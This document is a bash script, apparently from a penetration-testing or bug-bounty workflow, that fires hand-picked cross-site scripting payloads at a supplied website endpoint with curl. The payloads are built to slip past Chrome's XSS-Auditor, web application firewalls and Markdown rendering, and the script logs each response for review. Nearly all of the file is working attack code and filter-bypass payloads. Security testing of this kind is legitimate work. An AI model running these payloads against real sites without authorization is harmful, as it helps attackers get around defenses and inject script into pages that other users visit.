#!/bin/bash
#
# manual_xss_bypass.sh
#
# Manual XSS Bypass Testing - 100% Manual, No Scanners
# Tests various XSS bypass techniques using curl
#
# Usage:
#   ./manual_xss_bypass.sh <BASE_URL> <endpoint> <param>
#   ./manual_xss_bypass.sh http://target.com /search q
#
# Compliance: Manual testing only - uses curl, no automated scanners

set -e

BASE_URL="$1"
ENDPOINT="$2"
PARAM="$3"
EMAIL="${EMAIL:-test@example.com}"

if [ -z "$BASE_URL" ] || [ -z "$ENDPOINT" ] || [ -z "$PARAM" ]; then
    echo "Usage: $0 <BASE_URL> <endpoint> <param>"
    echo "Example: $0 http://target.com /search q"
    exit 1
fi

TIMESTAMP=$(date +%Y%m%d_%H%M%S)
RESULTS_DIR="advanced_xss_bypass_results_${TIMESTAMP}"
mkdir -p "$RESULTS_DIR"

echo "============================================================"
echo "Manual XSS Bypass Testing"
echo "============================================================"
echo "Target: $BASE_URL"
echo "Endpoint: $ENDPOINT"
echo "Parameter: $PARAM"
echo ""
echo "[*] MANUAL TESTING - No automated scanners"
echo "    Using curl with handcrafted payloads"
echo ""

# Chrome XSS-Auditor bypasses
echo "[*] Testing Chrome XSS-Auditor bypasses..."
CHROME_PAYLOADS=(
    "<svg><animate xlink:href=#x attributeName=href values=&#106;avascript:alert(1) /><a id=x><rect width=100 height=100 /></a>"
    "<script src=\"data:,alert(1)%250A-->"
    "<script>alert(1)</script"
)

for payload in "${CHROME_PAYLOADS[@]}"; do
    encoded=$(printf '%s' "$payload" | jq -sRr @uri)
    url="${BASE_URL}${ENDPOINT}?${PARAM}=${encoded}"
    
    echo "  → Testing: ${payload:0:50}..."
    curl -k -s -w "\nHTTP_CODE:%{http_code}\n" \
        -H "User-Agent: ManualXSSBypass/1.0" \
        -H "X-Candidate-Email: $EMAIL" \
        "$url" > "${RESULTS_DIR}/chrome_$(date +%s).txt" 2>&1 || true
    sleep 1
done

# WAF bypasses
echo ""
echo "[*] Testing WAF bypasses..."
WAF_PAYLOADS=(
    "\\');confirm(1);//"
    "<meter onmouseover=\"alert(1)\">"
    "<iframe/onload='this[\"src\"]=\"javas&Tab;cript:al\"+\"ert``\"';>"
)

for payload in "${WAF_PAYLOADS[@]}"; do
    encoded=$(printf '%s' "$payload" | jq -sRr @uri)
    url="${BASE_URL}${ENDPOINT}?${PARAM}=${encoded}"
    
    echo "  → Testing: ${payload:0:50}..."
    curl -k -s -w "\nHTTP_CODE:%{http_code}\n" \
        -H "User-Agent: ManualXSSBypass/1.0" \
        -H "X-Candidate-Email: $EMAIL" \
        "$url" > "${RESULTS_DIR}/waf_$(date +%s).txt" 2>&1 || true
    sleep 1
done

# Markdown XSS
echo ""
echo "[*] Testing Markdown XSS..."
MARKDOWN_PAYLOADS=(
    "[a](javascript:confirm(1))"
    "[a](javascript://www.google.com%0Aprompt(1))"
)

for payload in "${MARKDOWN_PAYLOADS[@]}"; do
    encoded=$(printf '%s' "$payload" | jq -sRr @uri)
    url="${BASE_URL}${ENDPOINT}?${PARAM}=${encoded}"
    
    echo "  → Testing: ${payload:0:50}..."
    curl -k -s -w "\nHTTP_CODE:%{http_code}\n" \
        -H "User-Agent: ManualXSSBypass/1.0" \
        -H "X-Candidate-Email: $EMAIL" \
        "$url" > "${RESULTS_DIR}/markdown_$(date +%s).txt" 2>&1 || true
    sleep 1
done

echo ""
echo "[*] Manual testing complete"
echo "[*] Results saved to: $RESULTS_DIR"
echo ""
echo "Next steps:"
echo "  1. Manually review each response file"
echo "  2. Check for payload reflection"
echo "  3. Verify if payloads bypass filters"
echo "  4. Document findings manually"



